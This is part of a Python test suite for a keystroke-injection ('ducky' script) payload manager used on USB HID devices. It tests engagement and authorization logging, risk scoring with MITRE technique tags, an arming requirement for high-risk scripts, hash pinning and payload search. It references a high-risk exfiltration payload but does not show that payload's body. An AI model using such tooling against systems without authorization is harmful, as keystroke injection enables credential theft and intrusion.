        self.assertIn("T1003", [t["id"] for t in run["risk"]["mitre_techniques"]])
        # Snapshot source is frozen beside the metadata.
        self.assertTrue((self.runs / snap["snapshot"]).is_file())

    def test_export_json_and_csv(self):
        rd.save_engagement_profile({
            "engagement": "ACME Q4", "authorization_ref": "RoE-42",
            "operator": "alice", "scope_notes": "lab only",
        })
        rd.record_run_snapshot(
            "hello.ducky", SAFE_PAYLOAD, "/dev/hidg0",
            {"success": True, "executed": 2, "total": 2}, armed=False)
        rd.record_run_snapshot(
            "exfil.ducky", HIGH_RISK_PAYLOAD, "/dev/hidg0",
            {"success": True, "executed": 6, "total": 6}, armed=True,
            parameters={"LHOST": "10.0.0.5"})

        j = rd.export_run_history("json", limit=10)
        self.assertTrue(j["success"], j)
        self.assertEqual(j["mimetype"], "application/json")
        self.assertTrue(j["filename"].endswith(".json"))
        parsed = json.loads(j["content"])
        self.assertEqual(parsed["engagement"]["engagement"], "ACME Q4")
        self.assertEqual(parsed["count"], 2)
        self.assertTrue(any(r["armed"] for r in parsed["runs"]))
        self.assertTrue(any(r["risk_level"] == "high" for r in parsed["runs"]))

        c = rd.export_run_history("csv", limit=10)
        self.assertTrue(c["success"], c)
        self.assertEqual(c["mimetype"], "text/csv")
        rows = list(csv.DictReader(io.StringIO(c["content"])))
        self.assertEqual(len(rows), 2)
        by_name = {r["name"]: r for r in rows}
        self.assertEqual(by_name["exfil.ducky"]["armed"], "True")
        self.assertEqual(by_name["exfil.ducky"]["risk_level"], "high")
        self.assertEqual(by_name["exfil.ducky"]["engagement"], "ACME Q4")
        self.assertEqual(by_name["exfil.ducky"]["authorization_ref"], "RoE-42")
        self.assertEqual(by_name["exfil.ducky"]["operator"], "alice")
        self.assertIn("T1071", by_name["exfil.ducky"]["mitre_techniques"])
        self.assertEqual(json.loads(by_name["exfil.ducky"]["parameters"]),
                         {"LHOST": "10.0.0.5"})
        self.assertEqual(by_name["hello.ducky"]["risk_level"], "low")
        self.assertEqual(by_name["hello.ducky"]["armed"], "False")
        self.assertFalse(rd.export_run_history("xml")["success"])

    def test_preflight_summary_for_installed_and_inline_scripts(self):
        rd.save_engagement_profile({"engagement": "ACME Q4"})
        self.add_local_source("lab", {"payloads/Exfil/payload.txt": HIGH_RISK_PAYLOAD})
        installed = rd.install_payload_from_source("lab", "Exfil")
        self.assertTrue(installed["success"], installed)
        pre = rd.preflight_script(script_name=installed["name"], device="/dev/hidg0")
        self.assertTrue(pre["success"], pre)
        self.assertEqual(pre["level"], "high")
        self.assertTrue(pre["requires_arming"])
        self.assertEqual(pre["engagement"]["engagement"], "ACME Q4")
        self.assertEqual(pre["installed_metadata"]["source"], "lab")
        self.assertTrue(pre["check"]["success"], pre["check"])
        self.assertTrue(pre["preflight"]["side_effects"])
        self.assertIn("Command and Control", pre["preflight"]["mitre_tactics"])

        inline = rd.preflight_script(source=SAFE_PAYLOAD, script_name="inline.ducky")
        self.assertTrue(inline["success"], inline)
        self.assertEqual(inline["level"], "low")
        self.assertFalse(inline["requires_arming"])
        self.assertFalse(rd.preflight_script(script_name="nonexistent.ducky")["success"])


class PinAndSearchTests(WorkspaceBase):
    def test_pin_annotations_and_drift_detection(self):
        src, _ = self.add_local_source("pinlab", {
            "payloads/One/payload.txt": SAFE_PAYLOAD,
        })
        pinned = rd.pin_payload_hash("pinlab", "One")
        self.assertTrue(pinned["success"], pinned)
        self.assertEqual(len(pinned["pin"]["hash"]), 64)
        listing = rd.list_payload_source("pinlab")
        p = listing["payloads"][0]
        self.assertTrue(p["pinned"])
        self.assertFalse(p["hash_mismatch"])
        self.assertEqual(p["pinned_hash"], pinned["pin"]["hash"])
        self.assertEqual(rd.list_payload_pins()["count"], 1)

        # Upstream change flips hash_mismatch while keeping the pin.
        _touch(src / "payloads" / "One" / "payload.txt",
               SAFE_PAYLOAD + "STRINGLN changed upstream\n")
        listing = rd.list_payload_source("pinlab")
        p = listing["payloads"][0]
        self.assertTrue(p["pinned"])
        self.assertTrue(p["hash_mismatch"])
        detail = rd.get_payload_source_details("pinlab", "One")
        self.assertTrue(detail["hash_mismatch"])

        self.assertTrue(rd.unpin_payload_hash("pinlab", "One")["success"])
        self.assertFalse(rd.unpin_payload_hash("pinlab", "One")["success"])
        self.assertFalse(rd.list_payload_source("pinlab")["payloads"][0]["pinned"])
        self.assertFalse(rd.pin_payload_hash("pinlab", "Missing")["success"])

    def test_body_search_and_metadata_search(self):
        src, _ = self.add_local_source("searchlab", {
            "payloads/Body/payload.txt": (
                "REM Body match\n"
                "REM Description: plain greeting\n"
                "DELAY 100\n"
                "STRINGLN supercalifragilistic marker\n"
            ),
            "payloads/Meta/payload.txt": (
                "REM Meta match\n"
                "STRINGLN hello\n"
            ),
        })
        _write_json(src / "payloads" / "Meta" / "payload.json", {
            "description": "mentions uniquedescriptiontoken here",
        })
        body = rd.search_payload_bodies("supercalifragilistic", source="searchlab")
        self.assertTrue(body["success"], body)
        hits = [h for h in body["results"] if h["source"] == "searchlab" and h["rel"] == "Body"]
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0]["matched_in"], "body")
        self.assertEqual(hits[0]["line_number"], 4)
        self.assertIn("supercalifragilistic", hits[0]["match_line"])
        self.assertEqual(hits[0]["trust"], "community")
        meta = rd.search_payload_bodies("uniquedescriptiontoken", source="searchlab")
        self.assertTrue(meta["success"])
        mhits = [h for h in meta["results"] if h["rel"] == "Meta"]
        self.assertEqual(len(mhits), 1)
        self.assertEqual(mhits[0]["matched_in"], "metadata")
        # Short or empty queries are rejected; other sources don't leak in.
        self.assertFalse(rd.search_payload_bodies("x")["success"])
        self.assertFalse(rd.search_payload_bodies("   ")["success"])
        wrong = rd.search_payload_bodies("supercalifragilistic", source="other")
        self.assertTrue(wrong["success"])
        self.assertEqual(wrong["results"], [])


if __name__ == "__main__":
    unittest.main()
